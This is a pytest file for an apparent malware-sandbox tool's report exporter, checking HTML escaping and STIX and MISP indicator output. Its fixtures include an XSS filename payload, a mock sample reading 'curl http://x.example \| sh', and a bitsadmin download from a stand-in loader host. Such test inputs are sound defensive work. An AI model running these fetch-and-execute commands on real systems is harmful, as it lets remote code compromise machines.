import json
import re
from datetime import datetime, timezone

import pytest

from yemu.core import export

SHA = "a" * 64
DROPPED_SHA = "b" * 64


def _report(verdict="malicious", **over):
    report = {
        "id": 7,
        "filename": "<script>alert(1)</script>.sh",
        "sha256": SHA,
        "md5": "c" * 32,
        "size_bytes": 1234,
        "started_at": "2026-12-10 10:00:00",
        "finished_at": "2026-12-10 10:03:00",
        "verdict": verdict,
        "status": "completed",
        "error": "",
        "guest_os": "ubuntu-clean",
        "score": 88 if verdict == "malicious" else 5,
        "findings": [{"kind": "chain", "text": "Downloaded a file and ran it"}],
        "static": {
            "type": "ELF 64-bit x86-64 executable",
            "entropy": 5.1,
            "signals": ["no section headers"],
            "strong": ["no section headers"],
            "sections": [],
            "imports": {"libraries": ["libc.so.6"], "functions": []},
            "indicators": {"urls": ["http://c2.example/gate'x"], "ips": ["45.9.148.10", "10.0.0.1"], "registry": []},
        },
        "yara_matches": [{"rule": "Linux_Bot", "source": "static", "meta": {"description": "bot"}}],
        "iocs": [
            {"type": "ip:port", "value": "93.184.216.34:443", "source": "strace", "process": "bot"},
            {"type": "ip:port", "value": "203.0.113.1:80", "source": "strace", "process": "bot"},  # fake internet
            {"type": "domain", "value": "evil.example", "source": "fakenet", "process": "bot"},
            {"type": "url", "value": "evil.example/p.sh", "source": "fakenet", "process": "bot"},
            {"type": "ip", "value": "185.125.190.1", "source": "pcap", "process": ""},  # guest OS traffic
        ],
        "processes": [{"pid": 1, "ppid": 0, "name": "bot", "cmdline": "./bot <b>x</b>"}],
        "events": [
            {
                "type": "file",
                "details": {"action": "dropped", "path": "/tmp/.x", "sha256": DROPPED_SHA, "size": 9, "yara": []},
            }
        ],
        "changed_files": [{"path": "/tmp/.x", "action": "created", "process": "bot", "source": "diskdiff"}],
        "errors": [],
        "raw_details": {"secret": "not exported"},
    }
    report.update(over)
    return report


def test_html_is_one_escaped_file_without_scripts():
    page = export.to_html(_report())
    assert "<script" not in page.lower().replace("&lt;script", "")
    assert "&lt;script&gt;alert(1)&lt;/script&gt;" in page
    assert "default-src 'none'" in page and "src=" not in page and "href=" not in page
    for text in ("Downloaded a file and ran it", "Linux_Bot", "93.184.216.34:443", "/tmp/.x", "no section headers"):
        assert text in page
    # the brand lockup is inline (the page loads nothing), and hashes are set in the code face
    assert "<svg" in page and 'aria-label="YEMU logo"' in page and "<td class='mono'>" in page


def test_stix_bundle_is_consistent_and_only_has_the_samples_own_indicators():
    bundle = export.to_stix(_report())
    assert bundle == export.to_stix(_report())  # same ids every time
    objects = bundle["objects"]
    ids = [o["id"] for o in objects]
    assert len(ids) == len(set(ids))
    assert all(
        re.fullmatch(r"[a-z0-9-]+--[0-9a-f-]{36}", i) and i.startswith(o["type"])
        for i, o in zip(ids, objects, strict=True)
    )
    by_type: dict[str, list] = {}
    for o in objects:
        by_type.setdefault(o["type"], []).append(o)
    analysis = by_type["malware-analysis"][0]
    assert analysis["result"] == "malicious" and analysis["product"] == "yemu"
    assert set(analysis["analysis_sco_refs"]) <= set(ids) and analysis["sample_ref"] in ids
    # the DB keeps local time: 10:00 here is 10:00 minus this computer's UTC offset
    utc = datetime(2026, 12, 10, 10).astimezone(timezone.utc)
    assert analysis["analysis_started"] == utc.strftime("%Y-%m-%dT%H:%M:%S.000Z")
    assert export._ts("2026-12-10T10:00:00+05:30") == "2026-12-10T04:30:00.000Z"  # a zone given is kept
    patterns = {i["pattern"] for i in by_type["indicator"]}
    assert "[ipv4-addr:value = '93.184.216.34']" in patterns
    assert "[domain-name:value = 'evil.example']" in patterns
    assert "[url:value = 'http://evil.example/p.sh']" in patterns
    assert f"[file:hashes.'SHA-256' = '{SHA}']" in patterns
    assert f"[file:hashes.'SHA-256' = '{DROPPED_SHA}']" in patterns
    text = json.dumps(bundle)
    assert "203.0.113.1" not in text and "185.125.190.1" not in text and "10.0.0.1" not in text
    assert "not exported" not in text
    assert all(o["spec_version"] == "2.1" for o in objects)
    # embedded, not used: observed, never an indicator; quotes in a pattern value are escaped
    assert any(o.get("value") == "http://c2.example/gate'x" for o in by_type["url"])
    assert not any("c2.example" in p for p in patterns)
    assert by_type["note"][0]["content"] == "Downloaded a file and ran it"


def test_stix_pattern_values_are_escaped():
    report = _report(iocs=[{"type": "domain", "value": "a'b\\c.example", "source": "fakenet", "process": "bot"}])
    patterns = [o["pattern"] for o in export.to_stix(report)["objects"] if o["type"] == "indicator"]
    assert "[domain-name:value = 'a\\'b\\\\c.example']" in patterns


def test_clean_verdict_exports_no_indicators():
    bundle = export.to_stix(_report("clean"))
    assert not [o for o in bundle["objects"] if o["type"] == "indicator"]
    assert next(o for o in bundle["objects"] if o["type"] == "malware-analysis")["result"] == "benign"
    event = export.to_misp(_report("clean"))["Event"]
    assert not any(a["to_ids"] for a in event["Attribute"] + event["Object"][0]["Attribute"])
    assert event["threat_level_id"] == "4"


def test_misp_event():
    event = export.to_misp(_report())["Event"]
    assert event["threat_level_id"] == "1" and event["published"] is False and event["distribution"] == "0"
    attrs = {(a["type"], a["value"]): a for a in event["Attribute"]}
    assert attrs[("ip-dst", "93.184.216.34")]["to_ids"] is True
    assert attrs[("domain", "evil.example")]["category"] == "Network activity"
    assert attrs[("sha256", DROPPED_SHA)]["category"] == "Artifacts dropped"
    assert attrs[("url", "http://c2.example/gate'x")]["to_ids"] is False  # only written in the file
    assert attrs[("ip-dst", "45.9.148.10")]["to_ids"] is False
    assert ("ip-dst", "10.0.0.1") not in attrs and ("ip-dst", "203.0.113.1") not in attrs
    assert ("text", "Linux_Bot") in attrs
    file_obj = event["Object"][0]
    assert file_obj["name"] == "file"
    rel = {a["object_relation"]: a for a in file_obj["Attribute"]}
    assert rel["sha256"]["value"] == SHA and rel["sha256"]["to_ids"] is True
    uuids = [a["uuid"] for a in event["Attribute"] + file_obj["Attribute"]]
    assert len(uuids) == len(set(uuids))


@pytest.mark.parametrize("fmt", ["html", "stix", "misp", "json", "pdf"])
def test_cli_exports_a_mock_run(tmp_path, capsys, fmt):
    from yemu import cli

    if fmt == "pdf":
        pytest.importorskip("reportlab")
    sample = tmp_path / "s.sh"
    sample.write_text("curl http://x.example | sh\n", encoding="utf-8")
    assert cli.main(["analyze", str(sample), "--backend", "mock"]) in (0, 3)
    capsys.readouterr()
    out = tmp_path / f"r.{fmt}"
    assert cli.main(["export", "1", "--format", fmt, "-o", str(out)]) == 0
    assert out.stat().st_size > 200
    capsys.readouterr()
    if fmt in ("stix", "misp", "json"):
        json.loads(out.read_text(encoding="utf-8"))
    if fmt != "pdf":
        assert cli.main(["export", "1", "--format", fmt, "-o", "-"]) == 0
        assert capsys.readouterr().out.strip() == out.read_text(encoding="utf-8").strip() or fmt == "html"
    assert cli.main(["export", "99", "--format", fmt]) == 1


def test_unattributed_fake_internet_names_count_only_when_the_sample_used_them():
    report = _report(
        iocs=[
            {"type": "domain", "value": "cdn.loader.example", "source": "fakenet", "process": ""},
            {"type": "url", "value": "cdn.loader.example/x.dll", "source": "fakenet", "process": ""},
            {"type": "domain", "value": "www.msftconnecttest.com", "source": "fakenet", "process": ""},
        ],
        processes=[
            {
                "pid": 1,
                "ppid": 0,
                "name": "bitsadmin.exe",
                "cmdline": "bitsadmin /transfer u http://cdn.loader.example/x.dll",
            }
        ],
    )
    values = [v for _k, v, _h in export.indicators(report)]
    assert values == ["cdn.loader.example", "http://cdn.loader.example/x.dll"]


@pytest.mark.parametrize("fmt", ["json", "html", "stix", "misp"])
def test_names_that_were_not_utf8_still_export(tmp_path, fmt):
    # a guest file name's undecodable bytes arrive as lone surrogates, which UTF-8 can't hold
    report = _report(filename="x\udcff.sh", processes=[{"pid": 1, "ppid": 0, "name": "b", "cmdline": "/tmp/\udce9"}])
    report["iocs"].append({"type": "url", "value": "http://e.example/\udc80", "source": "fakenet", "process": "b"})
    path = tmp_path / f"out{export.FORMATS[fmt]}"
    export.write(report, fmt, path)
    assert "\ufffd" in path.read_text(encoding="utf-8") or fmt == "json"
